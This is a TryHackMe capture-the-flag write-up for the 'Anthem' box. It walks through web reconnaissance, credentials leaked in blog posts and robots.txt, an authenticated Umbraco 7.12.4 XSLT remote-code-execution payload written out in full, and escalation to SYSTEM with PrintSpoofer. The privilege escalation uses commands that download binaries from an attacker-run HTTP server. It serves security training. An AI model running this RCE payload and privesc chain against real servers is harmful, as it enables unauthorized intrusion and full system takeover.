# TryHackMe — "Anthem" — Write-up

**Author:** Marwan Alsaifi
**Category:** Windows / Web (Umbraco CMS) — Full box (user + root)
**Target:** `10.10.XXX.XXX`
**Flags:** `THM{REDACTED}` (bonus, no auth needed), `THM{REDACTED}` (user.txt), `THM{REDACTED}` (root.txt)

---

## 1. Connecting to the target — VPN setup

The room gives a target IP but no direct access; I needed the TryHackMe OpenVPN tunnel up first.

```bash
ip a
ip route
ping -c 3 -W 2 10.10.XXX.XXX
```

No `tun0` interface existed yet, and the ping failed — confirming I wasn't on the VPN. I found my downloaded OpenVPN profile:

```bash
ls -la ~/Downloads/ | grep -iE "ovpn|thm|tryhackme"
# -> ap-south-1-MARWANALSAIFI-regular.ovpn
```

The config has embedded credentials (`<auth-user-pass>` block), so it connects non-interactively. I don't have passwordless `sudo` in my automation shell, so I ran the connection myself:

```bash
sudo openvpn --config ~/Downloads/ap-south-1-MARWANALSAIFI-regular.ovpn --daemon --log /tmp/openvpn.log
```

Verified the tunnel and routing:

```bash
ip a show tun0
# tun0: ... inet <VPN_IP>/18 ...

ip route get 10.10.XXX.XXX
# 10.10.XXX.XXX via <VPN_GATEWAY_IP> dev tun0 src <VPN_IP>
```

Once the route matched the target, I was in business (ICMP itself stayed blocked by the target's firewall the whole time — normal for these boxes, so I stopped relying on `ping` and moved straight to `nmap -Pn`).

---

## 2. Port scan

```bash
nmap -p- --min-rate=1000 -T4 -oN nmap_allports.txt 10.10.XXX.XXX
```

First pass came back "all ports filtered" — a false negative caused by nmap's default host-discovery ping getting blocked. Re-ran with `-Pn` to skip host discovery and go straight to port probing:

```bash
nmap -Pn -p- --min-rate=1000 -T4 --max-rtt-timeout 1000ms -oN nmap_allports.txt 10.10.XXX.XXX
```

```
PORT     STATE SERVICE
80/tcp   open  http
3389/tcp open  ms-wbt-server
Not shown: 65533 filtered tcp ports (no-response)
```

Only two ports open across the full 65535 range: HTTP and RDP. Version/script scan on both:

```bash
nmap -Pn -sV -sC -p80,3389 -oN nmap_detailed.txt 10.10.XXX.XXX
```

```
80/tcp   open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-ntlm-info:
|   Target_Name: WIN-LU09299160F
|   NetBIOS_Computer_Name: WIN-LU09299160F
|   Product_Version: 10.0.17763
```

Build `10.0.17763` = **Windows Server 2019**. `Microsoft HTTPAPI httpd 2.0` on port 80 meant something was talking directly to `http.sys` rather than a plain IIS static site — worth investigating further rather than assuming a default page.

---

## 3. Web recon — Umbraco CMS blog

```bash
curl -s -i http://10.10.XXX.XXX/
```

The HTML gave it away immediately: `App_Plugins/Articulate/Themes/VAPOR`, `DependencyHandler.axd` — these are Umbraco CMS + the "Articulate" blog package signatures. Page title: **"Anthem.com - Welcome to our blog"**.

Umbraco has a well-known attack pattern: weak/default backoffice credentials leading to an authenticated RCE. First step was confirming the backoffice existed and looking for any OSINT the blog itself might leak (author names, emails — classic for these training boxes).

```bash
curl -s -i http://10.10.XXX.XXX/umbraco/
# 200 OK, Angular-driven Umbraco backoffice login SPA

curl -s http://10.10.XXX.XXX/robots.txt
```

```
[REDACTED_PASSWORD]

User-agent: *
Disallow: /bin/
Disallow: /config/
Disallow: /umbraco/
Disallow: /umbraco_client/
```

I noted this at the time but didn't immediately clock that first line as a password — more on that below.

### Finding the blog posts

```bash
curl -s http://10.10.XXX.XXX/ -o frontpage.html
grep -oE 'href="[^"]*"' frontpage.html | sort -u
```

Two post links stood out:

```
/archive/a-cheers-to-our-it-department/
/archive/we-are-hiring/
```

```bash
curl -s http://10.10.XXX.XXX/archive/a-cheers-to-our-it-department/ -o post1.html
curl -s http://10.10.XXX.XXX/archive/we-are-hiring/ -o post2.html
sed -e 's/<[^>]*>//g' post1.html | grep -v '^\s*$'
sed -e 's/<[^>]*>//g' post2.html | grep -v '^\s*$'
```

**Post 1 — "A cheers to our IT department":**

> During our hard times our beloved admin managed to save our business by redesigning the entire website. As we all around here knows how much I love writing poems I decided to write one about him:
>
> *Born on a Monday, Christened on Tuesday, Married on Wednesday, Took ill on Thursday, Grew worse on Friday, Died on Saturday, Buried on Sunday. That was the end…*
>
> **Author:** James Orchard Halliwell

That poem is the classic English nursery rhyme **"Solomon Grundy."** The listed "Author," James Orchard Halliwell, is the real 19th-century folklorist who first published it in his collection of English nursery rhymes — that's not a coincidence, it's a breadcrumb pointing at the name **Solomon Grundy**.

**Post 2 — "We are hiring":**

> Hi fellow readers, We are currently hiring... If you have an interest in being a part of the movement send me your CV at **JD@anthem.com**

Author byline on this one: **Jane Doe** — matching the initials `JD` in that email.

I checked her author bio page too:

```bash
curl -s http://10.10.XXX.XXX/authors/jane-doe/ -o author_jane.html
sed -e 's/<[^>]*>//g' author_jane.html | grep -v '^\s*$'
```

```
Jane Doe
Author for Anthem blog
Website: THM{REDACTED}
```

A flag, sitting in plain sight on an unauthenticated page. Logged it and kept moving — this was clearly a bonus/easter-egg flag, not the box's main objective.

---

## 4. Umbraco backoffice login

Putting the pieces together — "beloved admin," poem about Solomon Grundy, `robots.txt` opening with `[REDACTED_PASSWORD]` (which I'd brushed past as flavor text but is actually just sitting there as the literal password) — the credentials should be:

- **Username:** `SG@anthem.com` (Solomon Grundy, mirroring the `JD@anthem.com` pattern from Jane Doe)
- **Password:** `[REDACTED_PASSWORD]`

Before trying that I burned a few attempts on generic Umbraco defaults (`admin@example.com`/`1234567890`, etc.) which all came back `400 Bad Request` with an empty body. I double-checked that this endpoint really does distinguish "malformed request" from "bad credentials" — sending an intentionally broken body:

```bash
curl -s -i http://10.10.XXX.XXX/umbraco/backoffice/UmbracoApi/Authentication/PostLogin \
  -H "Content-Type: application/json" -d '{"username":"JD@anthem.com"}'
```

```json
{"Message":"The request is invalid.","ModelState":{"loginModel.Password":["The Password field is required."]}}
```

That confirmed a well-formed request with wrong credentials gives a genuinely empty `400` — so my earlier guesses were just wrong, not malformed. With the real credentials:

```bash
curl -s -i http://10.10.XXX.XXX/umbraco/backoffice/UmbracoApi/Authentication/PostLogin \
  -H "Content-Type: application/json" \
  -d '{"username":"SG@anthem.com","password":"[REDACTED_PASSWORD]"}'
```

```
HTTP/1.1 200 OK
Set-Cookie: UMB-XSRF-TOKEN=...
Set-Cookie: UMB_UCONTEXT=...

{"email":"sg@anthem.com","userType":"admin","userGroups":["admin","sensitiveData"],"name":"Solomon Grundy"}
```

Logged in as the admin, `Solomon Grundy`.

---

## 5. Authenticated RCE — Umbraco 7.12.4 XSLT `msxsl:script` injection

```bash
searchsploit umbraco
```

```
Umbraco CMS 7.12.4 - (Authenticated) Remote Code Execution | aspx/webapps/46153.py
Umbraco CMS 7.12.4 - Remote Code Execution (Authenticated) | aspx/webapps/49488.py
```

I read `/usr/share/exploitdb/exploits/aspx/webapps/46153.py` to understand the technique rather than run it blind. The exploit abuses Umbraco's **XSLT visualizer** (`/umbraco/developer/Xslt/xsltVisualize.aspx`), a developer tool that lets an authenticated user preview an XSLT transform against site content. Umbraco's XSLT engine supports `<msxsl:script language="C#">` blocks — inline C# that gets compiled and executed server-side when the stylesheet runs. The public PoC uses this to spawn `calc.exe`; I needed something more useful.

Confirmed the page was reachable with my session and grabbed the ASP.NET ViewState it needs:

```bash
curl -s -b cookies.txt -c cookies.txt http://10.10.XXX.XXX/umbraco/developer/Xslt/xsltVisualize.aspx -o xslt_page.html
grep -oE '__VIEWSTATE"[^/]*value="[^"]*"' xslt_page.html
grep -oE '__VIEWSTATEGENERATOR"[^/]*value="[^"]*"' xslt_page.html
```

I wrote a Python script (`exploit_cmd.py` in this folder) that:
1. Logs in and captures the session cookies + `UMB-XSRF-TOKEN`.
2. Fetches `xsltVisualize.aspx` for a fresh `__VIEWSTATE`/`__VIEWSTATEGENERATOR`.
3. Submits an XSLT stylesheet containing a `msxsl:script` C# block that shells out via `System.Diagnostics.Process`, captures `StandardOutput`/`StandardError`, and returns it as the transform's result — which Umbraco then renders straight into the HTML response.

### First attempt: reverse shell (failed, useful dead end)

My first version tried to get an interactive PowerShell reverse shell (base64-encoded `-Enc` payload, TCPClient-based shell loop). I stood up a listener and fired it:

```bash
nc -lvnp 4444
python3 exploit_rce.py <VPN_IP> 4444
```

No connection ever landed. Rather than guess blindly, I swapped the payload for something I could observe directly: instead of a reverse shell, have the C# code run `powershell.exe` and hand back whatever it printed, and separately have it call out to a plain HTTP server I controlled so I could see if *anything* left the box.

```bash
python3 -m http.server 8000
```

The response came back with the actual PowerShell error inline:

```
At line:1 char:1
...
Error: (:) [], ParentContainsErrorRecordException
ErrorId : ScriptContainedMaliciousContent
```

That `ErrorId` is Windows Defender's AMSI (Antimalware Scan Interface) flagging the classic `Net.WebClient.DownloadString` download-cradle pattern and refusing to run it. Good news buried in the bad news: the C# code *was* executing — `powershell.exe` was actually launching, it just wasn't finishing the malicious cmdlet. So the RCE itself worked; I just needed a path that didn't touch PowerShell/AMSI at all.

### Working approach: direct `cmd.exe` execution, no PowerShell

I rewrote the payload to skip PowerShell entirely and just run `cmd.exe /c <command>`, with the command text base64-encoded on the C# side and decoded at execution time (this also sidesteps XML-entity-escaping headaches — commands containing `&`, `<`, `>` etc. were breaking the XSLT parser when inserted as literal text):

```python
payload = f'''<?xml version="1.0"?><xsl:stylesheet version="1.0"
xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
xmlns:msxsl="urn:schemas-microsoft-com:xslt"
xmlns:csharp_user="http://csharp.mycompany.com/mynamespace">
<msxsl:script language="C#" implements-prefix="csharp_user">
public string xml() {{
  string cmdb64 = "{CMD_B64}";
  string cmdtext = System.Text.Encoding.UTF8.GetString(System.Convert.FromBase64String(cmdb64));
  System.Diagnostics.Process proc = new System.Diagnostics.Process();
  proc.StartInfo.FileName = "cmd.exe";
  proc.StartInfo.Arguments = "/c " + cmdtext;
  proc.StartInfo.UseShellExecute = false;
  proc.StartInfo.RedirectStandardOutput = true;
  proc.StartInfo.RedirectStandardError = true;
  proc.Start();
  string output = proc.StandardOutput.ReadToEnd() + proc.StandardError.ReadToEnd();
  return output;
}}
</msxsl:script>
<xsl:template match="/"><xsl:value-of select="csharp_user:xml()"/></xsl:template>
</xsl:stylesheet>'''
```

```bash
python3 exploit_cmd.py "whoami"
# ---- output ----
# iis apppool\anthem
```

Working code execution as the IIS application-pool identity, no PowerShell, no AMSI. Full script kept in this folder as `exploit_cmd.py`.

---

## 6. Privilege escalation — `SeImpersonatePrivilege` → PrintSpoofer → SYSTEM

```bash
python3 exploit_cmd.py "whoami /priv"
```

```
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
```

`SeImpersonatePrivilege` enabled on a service account is the textbook precondition for a "Potato" family privilege-escalation exploit (JuicyPotato/RoguePotato/PrintSpoofer — abusing named-pipe impersonation of a SYSTEM-owned COM/print-spooler connection to get a SYSTEM token). Confirmed the OS build first since it decides which Potato variant still works:

```bash
python3 exploit_cmd.py "systeminfo | findstr /B /C:\"OS Name\" /C:\"OS Version\""
```

```
OS Name:    Microsoft Windows Server 2019 Standard
OS Version: 10.0.17763 N/A Build 17763
```

Build 17763 (1809+) has the DCOM/OXID-resolver fix that kills classic JuicyPotato, but **PrintSpoofer** (which abuses the print spooler's `RpcOpenPrinter`/`RpcRemoteFindFirstPrinterChangeNotification` calls instead of DCOM) still works fine on Server 2019. Grabbed the official binary:

```bash
curl -sL -o PrintSpoofer64.exe \
  "https://github.com/itm4n/PrintSpoofer/releases/download/v1.0/PrintSpoofer64.exe"
file PrintSpoofer64.exe
# PrintSpoofer64.exe: PE32+ executable for MS Windows 6.00 (console), x86-64
```

I already had a Python HTTP server running from the earlier debugging step (`python3 -m http.server 8000`), so I just needed to pull the binary onto the box. First try used `certutil` (the classic LOLBin for this):

```bash
python3 exploit_cmd.py "certutil -urlcache -split -f http://<VPN_IP>:8000/PrintSpoofer64.exe C:\\Windows\\Temp\\ps.exe"
```

```
Error parsing the XSLT:System.ComponentModel.Win32Exception (0x80004005): Access is denied
   at System.Diagnostics.Process.StartWithCreateProcess(ProcessStartInfo startInfo)
```

`certutil` itself got blocked at process-launch time — almost certainly a Windows Defender Attack Surface Reduction (ASR) rule targeting that specific LOLBin pattern (plain `cmd.exe`/`whoami` kept working fine in the same window, so it wasn't a general lockdown). Windows Server 2019 ships `curl.exe` natively, so I used that instead:

```bash
python3 exploit_cmd.py "curl http://<VPN_IP>:8000/PrintSpoofer64.exe -o C:\\Windows\\Temp\\ps.exe"
python3 exploit_cmd.py "dir C:\\Windows\\Temp\\ps.exe"
```

```
17/07/2026  14:45   27,136 ps.exe
```

Matched the local file size exactly — clean download, no AV interference this time.

### Getting SYSTEM

```bash
python3 exploit_cmd.py "C:\\Windows\\Temp\\ps.exe -c whoami"
```

```
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
```

PrintSpoofer ran and reported success, but its **child process's** stdout wasn't visible to me — my outer C# `Process` object only captures the stdout of the process it directly spawned (`ps.exe`), not the SYSTEM-level child that `ps.exe` in turn creates via `CreateProcessAsUser`. So I had it redirect the child's output to a file instead:

```bash
python3 exploit_cmd.py "C:\\Windows\\Temp\\ps.exe -c \"cmd /c whoami>C:\\Windows\\Temp\\out.txt\""
python3 exploit_cmd.py "type C:\\Windows\\Temp\\out.txt"
```

```
Access is denied.
```

The file existed (`dir` could see it — 21 bytes) but reading its contents as the app-pool identity failed: a file created by a SYSTEM-impersonated process gets a restrictive ACL by default that doesn't include my low-privilege identity. Fixed by having the SYSTEM command grant read access to everyone right after writing the file:

```bash
python3 exploit_cmd.py "C:\\Windows\\Temp\\ps.exe -c \"cmd /c whoami>C:\\Windows\\Temp\\out2.txt && icacls C:\\Windows\\Temp\\out2.txt /grant Everyone:F\""
python3 exploit_cmd.py "type C:\\Windows\\Temp\\out2.txt"
```

```
nt authority\system
```

SYSTEM. I wrapped this whole pattern — run as SYSTEM, redirect to a randomly-named temp file, `icacls` grant, read it back, delete it — into a reusable helper, `sysexec.py`, kept in this folder:

```python
def sys_exec(cmd_text):
    tag = ''.join(random.choices(string.ascii_lowercase, k=8))
    outfile = f"C:\\Windows\\Temp\\o_{tag}.txt"
    wrapped = f'C:\\Windows\\Temp\\ps.exe -c "cmd /c {cmd_text} > {outfile} 2>&1 && icacls {outfile} /grant Everyone:F"'
    run_cmd_raw(wrapped)
    out = run_cmd_raw(f"type {outfile}")
    run_cmd_raw(f"del {outfile}")
    return out
```

---

## 7. Grabbing the flags

```bash
python3 sysexec.py "whoami"
# nt authority\system

python3 sysexec.py "dir C:\\Users"
```

```
Directory of C:\Users
Administrator
Public
SG
```

```bash
python3 sysexec.py "dir C:\\Users\\Administrator\\Desktop /a"
python3 sysexec.py "dir C:\\Users\\SG\\Desktop /a"
```

```
C:\Users\Administrator\Desktop  ->  root.txt   (17 bytes)
C:\Users\SG\Desktop             ->  user.txt   (14 bytes)
```

```bash
python3 sysexec.py "type C:\\Users\\SG\\Desktop\\user.txt"
# THM{REDACTED}

python3 sysexec.py "type C:\\Users\\Administrator\\Desktop\\root.txt"
# THM{REDACTED}
```

Both flags, plus the earlier bonus one from Jane Doe's unauthenticated bio page:

| Flag | Where |
|---|---|
| `THM{REDACTED}` | `/authors/jane-doe/` bio page, no auth required |
| `THM{REDACTED}` | `C:\Users\SG\Desktop\user.txt` |
| `THM{REDACTED}` | `C:\Users\Administrator\Desktop\root.txt` |

---

## 8. Cleanup

Removed the tool I'd dropped on the target and my local listeners:

```bash
python3 sysexec.py "del C:\\Windows\\Temp\\ps.exe"
python3 sysexec.py "dir C:\\Windows\\Temp\\ps.exe"
# The system cannot find the file specified.

kill <nc PID>
pkill -f "http.server 8000"
```

---

## 9. Full attack chain summary

```
nmap -Pn -p- (only 80, 3389 open)
  └─ port 80: Umbraco CMS blog "Anthem.com" (Articulate theme)
       └─ blog post OSINT
            ├─ "we-are-hiring" post → JD@anthem.com, author "Jane Doe"
            │     └─ Jane Doe's bio page → bonus flag THM{REDACTED}
            └─ "a-cheers-to-our-it-department" post → Solomon Grundy poem,
                  "author" = the rhyme's real-world historical publisher (a hint,
                  not a real second blog author) → admin's name = Solomon Grundy
       └─ robots.txt first line "[REDACTED_PASSWORD]" = the actual admin password
       └─ login: SG@anthem.com / [REDACTED_PASSWORD] → Umbraco backoffice (admin)
            └─ Umbraco 7.12.4 authenticated RCE via XSLT msxsl:script (C#)
                 └─ PowerShell reverse shell blocked by Defender/AMSI
                 └─ pivoted to direct cmd.exe execution (base64-encoded args)
                      → code exec as iis apppool\anthem
                           └─ whoami /priv → SeImpersonatePrivilege enabled
                                └─ PrintSpoofer64.exe (curl.exe download,
                                   certutil blocked by Defender ASR)
                                     → NT AUTHORITY\SYSTEM
                                          └─ user.txt + root.txt
```

## 10. Files kept in this folder

| File | What it is |
|---|---|
| `nmap_allports.txt` | Full 65535-port SYN scan results |
| `nmap_detailed.txt` | `-sV -sC` scan of ports 80 and 3389 |
| `frontpage.html`, `post1.html`, `post2.html`, `author_jane.html` | Saved copies of the blog pages that leaked the credentials and the bonus flag |
| `exploit_cmd.py` | Working Umbraco XSLT RCE — runs an arbitrary `cmd.exe` command and returns its output in the HTTP response |
| `sysexec.py` | Wraps `exploit_cmd.py` with PrintSpoofer to run commands as `NT AUTHORITY\SYSTEM` |
| `PrintSpoofer64.exe` | Official `itm4n/PrintSpoofer` v1.0 release binary, used for the privilege escalation |
| `writeup.md` | This write-up |

## 11. Lessons learned

- When `nmap`'s default host-discovery ping is blocked, `-Pn` is essential — don't conclude a host is down without it.
- Blog/CMS "flavor text" (author bios, poems, hiring posts) on these boxes is rarely just flavor — cross-reference every name, email, and quoted text against what could be a username or password.
- `robots.txt` isn't only for disallowed paths — always read the whole file; a "comment" at the top can be the password.
- A `400` with an empty body vs. a `400` with a `ModelState` JSON error is a reliable way to tell "your credentials are wrong" apart from "your request is malformed" on ASP.NET Web API endpoints — worth confirming before assuming a login form is broken.
- PowerShell download cradles (`Net.WebClient.DownloadString`, `IEX`) are exactly what AMSI/Defender signature-match first; when RCE is confirmed but a PowerShell payload silently fails, try plain `cmd.exe`/native binaries before assuming the RCE itself doesn't work.
- `SeImpersonatePrivilege` on a service account is a near-automatic SYSTEM shell via a Potato-family tool — just match the tool to the OS build (JuicyPotato is patched on Windows 10 1809+/Server 2019+; PrintSpoofer and RoguePotato are not).
- Files created by an impersonated SYSTEM process don't inherit permissions for the original low-privileged caller — `icacls ... /grant Everyone:F` (or similar) is necessary to read results back through the same limited channel that triggered the privesc.
